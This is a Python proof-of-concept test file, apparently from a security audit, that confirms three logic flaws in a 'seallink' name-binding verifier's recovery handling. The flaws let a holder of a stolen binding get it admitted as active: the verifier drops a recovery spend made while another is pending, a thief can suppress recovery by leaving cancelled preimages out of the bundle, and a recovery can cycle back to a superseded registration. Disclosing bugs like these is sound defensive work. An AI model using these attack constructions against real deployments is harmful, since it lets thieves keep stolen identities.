#!/usr/bin/env python3
"""
PoC 01: Origin 0x0c Recovery Automaton Blind-Spot, Unknown-Preimage Recovery
Suppression, and Superseded-Registration Cycling (verify_origin_and_status).

Confirms three concrete vulnerabilities in tools/seallink_verifier.py:
  1A (BLOCKER): Active recovery seal spend occurring while a prior 0x0c
     transition is pending (H_1 < H_2 < H_3) is silently dropped because
     _inspect_active_rec_seal() is skipped while pending_rec is not None, and
     once pending_rec resolves at H_3, cur_h advances to H_3 + 1 > H_2 so
     _add_cand(H_2) drops H_2. Both a confirmed recovery burn AND a matured
     second 0x0c recovery rtx2 -> B_2 are completely ignored, leaving stolen
     binding B_1 admitted and already-spent rtx1:next_vout reported as active!
  1B (BLOCKER): Unknown-preimage 0x0c tx with >= 2 outputs matching exp_rec_spk
     (e.g., next_recovery_vout=0 + change output vout=1 to both_of_2) sets
     active_recovery_seal = None without burning or failing
     ORIGIN_STATUS_INCOMPLETE (lines 4302-4307). By omitting the cancelled
     rtx1 preimage from origin_bundle["recovery_bindings"], an attacker holding
     stolen B_1 suppresses a subsequent matured recovery rtx2 -> B_2 and gets
     stolen B_1 admitted as active!
  1C (MEDIUM): _try_open_0x0c (lines 4317-4375) never checks seen_binding_regs,
     allowing a 0x0c recovery to cycle back to an already-superseded binding B_1.
"""

from __future__ import annotations

import copy
import sys
from pathlib import Path

ROOT = Path(__file__).resolve().parents[2]
sys.path.insert(0, str(ROOT / "tools"))

import build_refusal_matrix as rm
import seallink_ref as sl
import seallink_verifier as sv


def _h32(label: str) -> str:
    return sl.sha256(f"poc01:{label}".encode("utf-8")).hex()


def _kp(label: str) -> dict:
    sk = sl.deterministic_privkey(f"poc01:{label}")
    return {"sk": sk, "xonly": sl.xonly_pubkey(sk), "comp": sl.compressed_pubkey(sk)}


def _spk_hex(pol: dict) -> str:
    return sl.compile_script_policy(pol)[0].hex()


def _make_binding(
    origin_id: str,
    name: str,
    reg: dict,
    owner_pol: dict,
    seq: int,
    supersedes_binding_id: str,
    next_recovery_policy: dict,
    next_vout: int = 0,
) -> dict:
    return {
        "binding_mode": "recovery",
        "genesis": rm.GENESIS_MAIN,
        "name": name,
        "network": "main",
        "next_recovery_policy": next_recovery_policy,
        "next_recovery_vout": next_vout,
        "origin_id": origin_id,
        "owner_policy": owner_pol,
        "registration": reg,
        "seq": seq,
        "supersedes_binding_id": supersedes_binding_id,
        "type": "seallink-name-binding/1",
    }


def _add_name(chain: dict, name: str, reg: dict, owner_pol: dict, origin_id: str, first_h: int) -> None:
    chain["names"][name] = sv.make_name_history(
        name, reg, owner_pol, {"link": {"origin": origin_id}}, first_height=first_h, update_height=first_h + 1
    )


def _add_0x10_cancel(chain: dict, b1_name: str, b1_reg: dict, b1_pol: dict, cand_id: str, cancel_h: int) -> str:
    """Append a writer-verified OP_NAME_UPDATE with OP_RETURN 0x10 cancelling cand_id on B1."""
    nrec = chain["names"][b1_name]
    prev_u = nrec["updates"][-1]
    prev_val = sv.sl.parse_name_output(bytes.fromhex(prev_u["output_script_hex"]))["value"]
    cancel_txid = _h32(f"cancel-{cand_id}-{cancel_h}")
    spk, _ = sl.compile_script_policy(b1_pol)
    out_script = sl.encode_name_output("NAME_UPDATE", spk, name=b1_name.encode("utf-8"), value=prev_val.encode("utf-8")).hex()
    nrec["updates"].append({
        "block_time": 1795220000,
        "confirmed_height": cancel_h,
        "op": "NAME_UPDATE",
        "opreturn_hex": sl.encode_opreturn(0x10, cand_id).hex(),
        "output_script_hex": out_script,
        "owner_policy": copy.deepcopy(b1_pol),
        "prev_input": {
            "sighash_bytes": [0x01],
            "txid": prev_u["txid"],
            "vout": prev_u["vout"],
            "witness_policy": copy.deepcopy(prev_u["owner_policy"]),
        },
        "txid": cancel_txid,
        "vout": 0,
    })
    return cancel_txid


def test_1a_blindspot_drops_confirmed_spend_and_recovery_during_pending_0x0c() -> None:
    of = rm._base_origin_fixture()
    chain = of["chain"]
    ob = of["origin_bundle"]
    origin_p = ob["origin"]["payload"]
    origin_id = sl.object_id(origin_p)
    nr = origin_p["name_recovery"]
    rec_spk = _spk_hex(nr["recovery_seal"]["script_policy"])
    b1 = ob["name_binding"]
    b1_name = b1["name"]

    # Scenario 1A-i: rtx1 (0x0c) at H_1=749200 opens pending_rec (deadline 749344)
    # and advances active_recovery_seal -> rtx1:0.
    # At H_2=749210, rtx1:0 is spent by rtx2 (valid 0x0c recovery -> B_2, deadline 749354!).
    # At H_3=749250, B_1 broadcasts 0x10 cancelling rtx1 (NOT rtx2!).
    # Tip is 749500 (> 749354, so rtx2 has matured by 146 blocks!).
    b1_id = sl.object_id(b1)
    rec_pol = nr["recovery_seal"]["script_policy"]
    cand1_pol = {"kind": "key", "pk": _kp("cand1-own")["comp"]}
    cand1_reg = {"txid": _h32("cand1-reg"), "vout": 0}
    cand1 = _make_binding(origin_id, "id/cand-one", cand1_reg, cand1_pol, seq=2, supersedes_binding_id=b1_id, next_recovery_policy=rec_pol, next_vout=0)
    cand1_id = sl.object_id(cand1)
    _add_name(chain, "id/cand-one", cand1_reg, cand1_pol, origin_id, first_h=749180)

    cand2_pol = {"kind": "key", "pk": _kp("cand2-own")["comp"]}
    cand2_reg = {"txid": _h32("cand2-reg"), "vout": 0}
    cand2 = _make_binding(origin_id, "id/cand-two", cand2_reg, cand2_pol, seq=2, supersedes_binding_id=b1_id, next_recovery_policy=rec_pol, next_vout=0)
    cand2_id = sl.object_id(cand2)
    _add_name(chain, "id/cand-two", cand2_reg, cand2_pol, origin_id, first_h=749190)

    rtx1_id = _h32("rtx1-0x0c")
    rtx2_id = _h32("rtx2-0x0c")
    orig_rec_txid = nr["recovery_seal"]["txid"]
    chain["txs"][orig_rec_txid]["outputs"]["0"]["spent_by_txid"] = rtx1_id
    chain["txs"][rtx1_id] = {
        "confirmed_height": 749200,
        "inputs": [sv.make_segwit_input(orig_rec_txid, 0)],
        "opreturn_hex": sl.encode_opreturn(0x0c, cand1_id).hex(),
        "outputs": {
            "0": {"script_pubkey_hex": rec_spk, "spent_by_txid": rtx2_id},
        },
    }
    chain["txs"][rtx2_id] = {
        "confirmed_height": 749210,
        "inputs": [sv.make_segwit_input(rtx1_id, 0)],
        "opreturn_hex": sl.encode_opreturn(0x0c, cand2_id).hex(),
        "outputs": {
            "0": {"script_pubkey_hex": rec_spk},
        },
    }
    _add_0x10_cancel(chain, b1_name, b1["registration"], b1["owner_policy"], cand1_id, cancel_h=749250)
    ob["recovery_bindings"] = [cand1, cand2]
    rm.sync_chain_tip(chain, height=749500)

    v = sv.Tier1Verifier(trusted_origin_issuer_pins=of["trusted_origin_issuer_pins"])
    state, err = v.verify_origin_and_status(ob, sv.ChainView(chain))
    assert err is None and state is not None, f"Unexpected error: {err}"
    # EXPLOIT PROOF: Automaton dropped rtx2 at H_2=749210, returned old B_1,
    # and reports already-spent rtx1:0 as the active_recovery_seal!
    assert state["binding"]["name"] == b1_name, f"Expected stolen B1, got {state['binding']['name']}"
    assert state["active_recovery_seal"]["txid"] == rtx1_id and state["active_recovery_seal"]["vout"] == 0
    assert state["recovery_burned"] is False
    print("[CONFIRMED 1A-i BLOCKER] Confirmed 0x0c recovery rtx2 -> id/cand-two (H=749210) silently dropped while rtx1 pending:")
    print(f"  Returned binding       = {state['binding']['name']} (expected id/cand-two or burn)")
    print(f"  active_recovery_seal   = {state['active_recovery_seal']} (ALREADY SPENT by rtx2={rtx2_id[:16]}...)")

    # Scenario 1A-ii: rtx1:0 is BURNED (spent to a burn script without 0x0c) at H_2=749210
    # while rtx1 is pending; 0x10 cancels rtx1 at H_3=749250. Verifier reports recovery_burned=False!
    chain_burn = copy.deepcopy(chain)
    burn_txid = _h32("burn-tx")
    chain_burn["txs"][rtx1_id]["outputs"]["0"]["spent_by_txid"] = burn_txid
    chain_burn["txs"][burn_txid] = {
        "confirmed_height": 749210,
        "inputs": [sv.make_segwit_input(rtx1_id, 0)],
        "outputs": {"0": {"script_pubkey_hex": "0014" + ("aa" * 20)}},
    }
    ob_burn = copy.deepcopy(ob)
    ob_burn["recovery_bindings"] = [cand1]
    state_b, err_b = v.verify_origin_and_status(ob_burn, sv.ChainView(chain_burn))
    assert err_b is None and state_b is not None
    assert state_b["recovery_burned"] is False
    assert state_b["active_recovery_seal"]["txid"] == rtx1_id and state_b["active_recovery_seal"]["vout"] == 0
    print("[CONFIRMED 1A-ii BLOCKER] Confirmed recovery seal BURN at H=749210 silently dropped -> recovery_burned=False!")


def test_1b_unknown_preimage_two_matching_outputs_suppresses_recovery() -> None:
    of = rm._base_origin_fixture()
    chain = of["chain"]
    ob = of["origin_bundle"]
    origin_p = ob["origin"]["payload"]
    origin_id = sl.object_id(origin_p)
    nr = origin_p["name_recovery"]
    rec_spk = _spk_hex(nr["recovery_seal"]["script_policy"])
    b1 = ob["name_binding"]
    b1_name = b1["name"]

    # Honest history:
    # 1. rtx1 (0x0c) at H=749200 creates vout=0 (next_recovery_vout) AND vout=1 (change output
    #    paying to the same both_of_2 recovery scriptPubKey).
    # 2. B_1 cancels rtx1 via 0x10 at H=749220.
    # 3. Later at H=749300, real recovery rtx2 (0x0c) spends rtx1:0 -> B_2 (id/recovered-leo),
    #    maturing at H=749444. Tip is H=749600.
    b1_id = sl.object_id(b1)
    rec_pol = nr["recovery_seal"]["script_policy"]
    cand1_pol = {"kind": "key", "pk": _kp("1b-cand1")["comp"]}
    cand1_reg = {"txid": _h32("1b-cand1-reg"), "vout": 0}
    cand1 = _make_binding(origin_id, "id/aborted-1b", cand1_reg, cand1_pol, seq=2, supersedes_binding_id=b1_id, next_recovery_policy=rec_pol, next_vout=0)
    cand1_id = sl.object_id(cand1)
    _add_name(chain, "id/aborted-1b", cand1_reg, cand1_pol, origin_id, first_h=749180)

    b2_pol = {"kind": "key", "pk": _kp("1b-b2")["comp"]}
    b2_reg = {"txid": _h32("1b-b2-reg"), "vout": 0}
    b2 = _make_binding(origin_id, "id/recovered-leo", b2_reg, b2_pol, seq=2, supersedes_binding_id=b1_id, next_recovery_policy=rec_pol, next_vout=0)
    b2_id = sl.object_id(b2)
    _add_name(chain, "id/recovered-leo", b2_reg, b2_pol, origin_id, first_h=749280)

    rtx1_id = _h32("1b-rtx1")
    rtx2_id = _h32("1b-rtx2")
    orig_rec_txid = nr["recovery_seal"]["txid"]
    chain["txs"][orig_rec_txid]["outputs"]["0"]["spent_by_txid"] = rtx1_id
    chain["txs"][rtx1_id] = {
        "confirmed_height": 749200,
        "inputs": [sv.make_segwit_input(orig_rec_txid, 0)],
        "opreturn_hex": sl.encode_opreturn(0x0c, cand1_id).hex(),
        "outputs": {
            "0": {"script_pubkey_hex": rec_spk, "spent_by_txid": rtx2_id},
            "1": {"script_pubkey_hex": rec_spk},  # change output to same both_of_2 script
        },
    }
    chain["txs"][rtx2_id] = {
        "confirmed_height": 749300,
        "inputs": [sv.make_segwit_input(rtx1_id, 0)],
        "opreturn_hex": sl.encode_opreturn(0x0c, b2_id).hex(),
        "outputs": {"0": {"script_pubkey_hex": rec_spk}},
    }
    _add_0x10_cancel(chain, b1_name, b1["registration"], b1["owner_policy"], cand1_id, cancel_h=749220)
    rm.sync_chain_tip(chain, height=749600)

    v = sv.Tier1Verifier(trusted_origin_issuer_pins=of["trusted_origin_issuer_pins"])
    # Honest presentation with both preimages resolves to id/recovered-leo:
    ob_honest = copy.deepcopy(ob)
    ob_honest["recovery_bindings"] = [cand1, b2]
    st_honest, err_honest = v.verify_origin_and_status(ob_honest, sv.ChainView(chain))
    assert err_honest is None and st_honest is not None
    assert st_honest["binding"]["name"] == "id/recovered-leo", f"Honest path failed: {st_honest['binding']['name']}"

    # ATTACK: Thief holding stolen old B_1 simply omits cand1 (and b2) from recovery_bindings!
    # Line 4302-4307 sets active_recovery_seal = None without burning or failing ORIGIN_STATUS_INCOMPLETE!
    ob_attack = copy.deepcopy(ob)
    ob_attack["recovery_bindings"] = []
    st_atk, err_atk = v.verify_origin_and_status(ob_attack, sv.ChainView(chain))
    assert err_atk is None and st_atk is not None, f"Expected exploit ADMIT, got {err_atk}"
    assert st_atk["binding"]["name"] == b1_name
    assert st_atk["active_recovery_seal"] is None
    assert st_atk["recovery_burned"] is False
    print("[CONFIRMED 1B BLOCKER] Omitting cancelled 0x0c preimage with 2 matching outputs erases active_recovery_seal:")
    print(f"  Honest verifier resolves active binding  = {st_honest['binding']['name']}")
    print(f"  Attacker-pruned bundle resolves binding  = {st_atk['binding']['name']} (err={err_atk}, active_recovery_seal={st_atk['active_recovery_seal']})")


def test_1c_0x0c_allows_cycling_back_to_superseded_registration() -> None:
    of = rm._base_origin_fixture()
    chain = of["chain"]
    ob = of["origin_bundle"]
    origin_p = ob["origin"]["payload"]
    origin_id = sl.object_id(origin_p)
    nr = origin_p["name_recovery"]
    rec_spk = _spk_hex(nr["recovery_seal"]["script_policy"])
    b1 = ob["name_binding"]

    b1_id = sl.object_id(b1)
    rec_pol = nr["recovery_seal"]["script_policy"]
    # Step 1: rtx1 recovers B_1 -> B_2 at H=749200 (matures 749344).
    b2_pol = {"kind": "key", "pk": _kp("1c-b2")["comp"]}
    b2_reg = {"txid": _h32("1c-b2-reg"), "vout": 0}
    b2 = _make_binding(origin_id, "id/leo-v2", b2_reg, b2_pol, seq=2, supersedes_binding_id=b1_id, next_recovery_policy=rec_pol, next_vout=0)
    b2_id = sl.object_id(b2)
    _add_name(chain, "id/leo-v2", b2_reg, b2_pol, origin_id, first_h=749180)

    # Step 2: rtx2 recovers B_2 BACK to already-superseded registration B_1 at H=749400 (matures 749544)!
    b3_back_to_b1 = _make_binding(origin_id, b1["name"], b1["registration"], b1["owner_policy"], seq=3, supersedes_binding_id=b2_id, next_recovery_policy=rec_pol, next_vout=0)
    b3_id = sl.object_id(b3_back_to_b1)

    rtx1_id = _h32("1c-rtx1")
    rtx2_id = _h32("1c-rtx2")
    orig_rec_txid = nr["recovery_seal"]["txid"]
    chain["txs"][orig_rec_txid]["outputs"]["0"]["spent_by_txid"] = rtx1_id
    chain["txs"][rtx1_id] = {
        "confirmed_height": 749200,
        "inputs": [sv.make_segwit_input(orig_rec_txid, 0)],
        "opreturn_hex": sl.encode_opreturn(0x0c, b2_id).hex(),
        "outputs": {"0": {"script_pubkey_hex": rec_spk, "spent_by_txid": rtx2_id}},
    }
    chain["txs"][rtx2_id] = {
        "confirmed_height": 749400,
        "inputs": [sv.make_segwit_input(rtx1_id, 0)],
        "opreturn_hex": sl.encode_opreturn(0x0c, b3_id).hex(),
        "outputs": {"0": {"script_pubkey_hex": rec_spk}},
    }
    ob["recovery_bindings"] = [b2, b3_back_to_b1]
    rm.sync_chain_tip(chain, height=749700)

    v = sv.Tier1Verifier(trusted_origin_issuer_pins=of["trusted_origin_issuer_pins"])
    st, err = v.verify_origin_and_status(ob, sv.ChainView(chain))
    assert err is None and st is not None
    assert st["binding"]["name"] == b1["name"] and st["binding"]["seq"] == 3
    print("[CONFIRMED 1C MEDIUM] 0x0c recovery cycled back to already-superseded registration B_1:")
    print(f"  Returned binding = {st['binding']['name']} (seq={st['binding']['seq']}, same reg as superseded B_1)")


if __name__ == "__main__":
    test_1a_blindspot_drops_confirmed_spend_and_recovery_during_pending_0x0c()
    test_1b_unknown_preimage_two_matching_outputs_suppresses_recovery()
    test_1c_0x0c_allows_cycling_back_to_superseded_registration()
    print("\nALL PoC 01 EXPLOITS CONFIRMED.")
